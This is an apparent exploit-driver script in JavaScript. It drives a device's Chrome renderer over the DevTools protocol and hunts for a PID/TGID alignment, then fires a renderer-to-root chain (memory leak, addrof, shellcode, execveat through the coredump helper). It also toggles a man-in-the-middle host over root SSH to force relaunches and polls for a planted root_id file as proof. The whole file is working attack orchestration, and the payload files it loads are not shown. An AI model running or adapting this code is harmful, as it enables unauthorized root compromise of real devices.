// Long-run alignment hunter (single process, fast cycle, built-in recovery + firing).
// Fact base: P (inner PID) and G (outer TGID) are frozen per renderer; only a NEW renderer
// gets a new (P,G). Crossing https<->file site-isolation mints one. gap descends by dgap≈2..36
// per creation, so landing exactly on 0 is a ~1/E[dgap] lottery per pass over pid_max=4096.
import { appendFileSync, readFileSync } from 'node:fs';
const HOST='192.168.9.96', PORT='9222';
const RECV='https://cast.001060.xyz/receiver.html';
const FILE='file:///data/chrome/';
const PIDTID=readFileSync('/tmp/exploit_pidtid.js','utf8');
const FINAL=readFileSync('/tmp/exploit_execveat_final.js','utf8');
const LOG='/tmp/hunter.log';
const MAX=parseInt(process.argv[2]||'100000');
const sleep=ms=>new Promise(r=>setTimeout(r,ms));
function log(s){ const line=new Date().toISOString().slice(11,19)+' '+s; console.log(line); try{appendFileSync(LOG,line+'\n');}catch(e){} }
async function cdpAlive(){ try{ const r=await fetch(`http://${HOST}:${PORT}/json`,{signal:AbortSignal.timeout(2500)}); return r.ok; }catch(e){ return false; } }
async function connect(url){
  try{
    const ws=new WebSocket(url);
    const st={ws,id:0,pend:new Map(),alive:true};
    ws.addEventListener('message',ev=>{const m=JSON.parse(typeof ev.data==='string'?ev.data:ev.data.toString());
      if(m.id&&st.pend.has(m.id)){const p=st.pend.get(m.id);st.pend.delete(m.id);
        m.error?p.rej(new Error(JSON.stringify(m.error))):p.res(m.result);}});
    ws.addEventListener('close',()=>{st.alive=false;});
    await new Promise((res,rej)=>{ws.addEventListener('open',res);ws.addEventListener('error',rej);
      setTimeout(()=>rej(new Error('open timeout')),6000);});
    st.send=(method,params={},to=10000)=>new Promise((res,rej)=>{
      if(!st.alive) return rej(new Error('ws closed'));
      const mid=++st.id; st.pend.set(mid,{res,rej});
      ws.send(JSON.stringify({id:mid,method,params}));
      setTimeout(()=>{if(st.pend.has(mid)){st.pend.delete(mid);rej(new Error('timeout '+method));}},to);
    });
    return st;
  }catch(e){ return null; }
}
async function openPair(){
  const ver=await (await fetch(`http://${HOST}:${PORT}/json/version`,{signal:AbortSignal.timeout(3000)})).json();
  const browser=await connect(ver.webSocketDebuggerUrl);
  if(!browser) return null;
  const tgts=await (await fetch(`http://${HOST}:${PORT}/json`,{signal:AbortSignal.timeout(3000)})).json();
  const pt=(tgts||[]).find(t=>t.type==='page')||(tgts||[])[0];
  if(!pt) return null;
  const page=await connect(pt.webSocketDebuggerUrl);
  if(!page) return null;
  return {browser,page};
}
async function relaunch(){
  const {execSync}=await import('node:child_process');
  try{ execSync('timeout 30 python3 /tmp/cast_relaunch.py',{stdio:'ignore',timeout:32000}); }catch(e){}
  for(let i=0;i<20;i++){ await sleep(600); if(await cdpAlive()) return true; }
  return false;
}
async function recover(){
  log('[recover] connectivity edge + STOP/LAUNCH');
  const {execSync}=await import('node:child_process');
  const cmd='ssh -o BatchMode=yes -o ConnectTimeout=8 root@192.168.9.72 \'L=/home/tkiethuynh/mitm/mitm.log; n0=$(grep -c FAIL_CONN $L); touch /home/tkiethuynh/mitm/fail_conn; for i in $(seq 1 20); do sleep 2; n=$(grep -c FAIL_CONN $L); [ $((n-n0)) -ge 4 ] && break; done; sleep 2; rm -f /home/tkiethuynh/mitm/fail_conn\'';
  try{ execSync(cmd,{stdio:'ignore',timeout:80000}); }catch(e){}
  return await relaunch();
}
async function proofFiles(){
  const {execSync}=await import('node:child_process');
  try{
    const out=execSync("node /tmp/raw.mjs 'file:///data/'",{timeout:30000}).toString();
    const j=JSON.parse(out.trim().split('\n').pop());
    return (j.names||[]).filter(n=>n==='root_id'||n.startsWith('root_id'));
  }catch(e){ return null; }
}
// Intermediate evidence: if dumpstate ran, a /tmp/minidump-* file exists. Its presence tells us
// the popen fired (so the basename->script ran too), absence means coredump.sh/LCR never got there.
async function tmpMinidumps(){
  const {execSync}=await import('node:child_process');
  try{
    const out=execSync("node /tmp/raw.mjs 'file:///tmp/'",{timeout:30000}).toString();
    const j=JSON.parse(out.trim().split('\n').pop());
    return (j.names||[]).filter(n=>/minidump/i.test(n));
  }catch(e){ return null; }
}
async function main(){
  if(!(await cdpAlive())) { if(!(await recover())) { log('FATAL no cdp'); process.exit(2);} }
  let pair=await openPair(); if(!pair){ log('FATAL no pair'); process.exit(2); }
  let {browser,page}=pair;
  try{ await page.send('Page.navigate',{url:RECV},8000); }catch(e){}
  await sleep(800);
  let base=new Set((await browser.send('SystemInfo.getProcessInfo')).processInfo.filter(x=>x.type==='renderer').map(x=>x.id));
  let best=9999, fails=0, cyc=0;
  const t0=Date.now();
  for(cyc=0;cyc<MAX;cyc++){
    if(!(await cdpAlive())){ if(!(await recover())){ log('FATAL lost'); process.exit(2);} pair=await openPair(); if(!pair){log('FATAL re-pair');process.exit(2);} browser=pair.browser; page=pair.page;
      try{ await page.send('Page.navigate',{url:RECV},8000); }catch(e){} await sleep(700);
      try{ base=new Set((await browser.send('SystemInfo.getProcessInfo')).processInfo.filter(x=>x.type==='renderer').map(x=>x.id)); }catch(e){}
      continue; }
    let P=null,G=null;
    try{
      await page.send('Page.navigate',{url:FILE},7000);
      await sleep(380);
      const r=await page.send('Runtime.evaluate',{expression:PIDTID,returnByValue:true});
      const m=/ret=(\d+)/.exec(String((r.result&&r.result.value)||''));
      if(m) P=parseInt(m[1])>>16;
      const s=(await browser.send('SystemInfo.getProcessInfo')).processInfo;
      const fresh=s.filter(x=>x.type==='renderer'&&!base.has(x.id)).map(x=>x.id);
      base=new Set(s.filter(x=>x.type==='renderer').map(x=>x.id));
      if(fresh.length) G=Math.max(...fresh);
    }catch(e){
      fails++; log('ERR c'+cyc+' '+e.message);
      if(fails%4===0){ await recover(); }
      pair=await openPair(); if(pair){ browser=pair.browser; page=pair.page;
        try{ await page.send('Page.navigate',{url:RECV},8000); }catch(_){}
        await sleep(600);
        try{ base=new Set((await browser.send('SystemInfo.getProcessInfo')).processInfo.filter(x=>x.type==='renderer').map(x=>x.id)); }catch(_){}
      }
      continue;
    }
    if(P==null||G==null){ log('SKIP c'+cyc+' P='+P+' G='+G); try{await page.send('Page.navigate',{url:RECV},7000);}catch(e){} await sleep(300); continue; }
    fails=0;
    const gap=((P-G)%4096+4096)%4096;
    if(gap<best) best=gap;
    const secs=((Date.now()-t0)/1000/Math.max(cyc,1)).toFixed(2);
    log(`c${cyc} P=${P} G=${G} gap=${gap} best=${best} ${secs}s/cyc`);
    if(gap===0){
      log('*** gap==0 -> FIRING ***');
      // F70: the renderer's PR_GET_DUMPABLE is 0, and fs/coredump.c:492 bails before the
      // core_pattern helper when !__get_dumpable(). Clear that gate on THIS renderer first.
      try{
        const sd=readFileSync('/tmp/exploit_prctl_setdump.js','utf8');
        const r=await page.send('Runtime.evaluate',{expression:sd,returnByValue:true},15000);
        log('  set_dumpable: '+String(r.result&&r.result.value).slice(-40));
      }catch(e){ log('  set_dumpable err '+e.message); }
      let out='';
      // FIRE: the exploit chain (leak -> addrof -> shellcode -> execveat) can take well over
      // 20s on this 32-bit device. A Runtime.evaluate timeout is AMBIGUOUS (renderer replaced
      // => callback never returns), so give it a long window and do not treat timeout as failure.
      try{ const f=await page.send('Runtime.evaluate',{expression:FINAL,returnByValue:true},90000); out=String(f.result&&f.result.value); }
      catch(e){ out='fire-eval-'+e.message; }
      log('fire: '+out);
      // Poll for the independent proof for up to ~2 min; the crash -> coredump.sh ->
      // live_crash_reporter path is asynchronous.
      for(let w=0; w<20; w++){
        await sleep(6000);
        const pf=await proofFiles();
        if(pf && pf.length){ log('PROOF(early) /data/root_id : '+JSON.stringify(pf)); break; }
        const md=await tmpMinidumps();
        if(md && md.length) log('  dumpstate RAN (minidump present): '+JSON.stringify(md));
        if(w%3===2) log('  waiting for proof... '+(w+1)*6+'s minidumps='+JSON.stringify(md));
      }
      if(!(await cdpAlive())) await recover();
      const p=await proofFiles();
      log('PROOF /data/root_id : '+JSON.stringify(p));
      try{ appendFileSync('/tmp/HIT.json',JSON.stringify({P,G,out,p,when:new Date().toISOString()})+'\n'); }catch(e){}
      process.exit(p&&p.length?0:3);
    }
    try{ await page.send('Page.navigate',{url:RECV},7000); }catch(e){}
    await sleep(200);
  }
  log('budget done cyc='+cyc+' best='+best);
}
main().catch(e=>{ log('FATAL '+e.message+' '+e.stack); process.exit(4); });
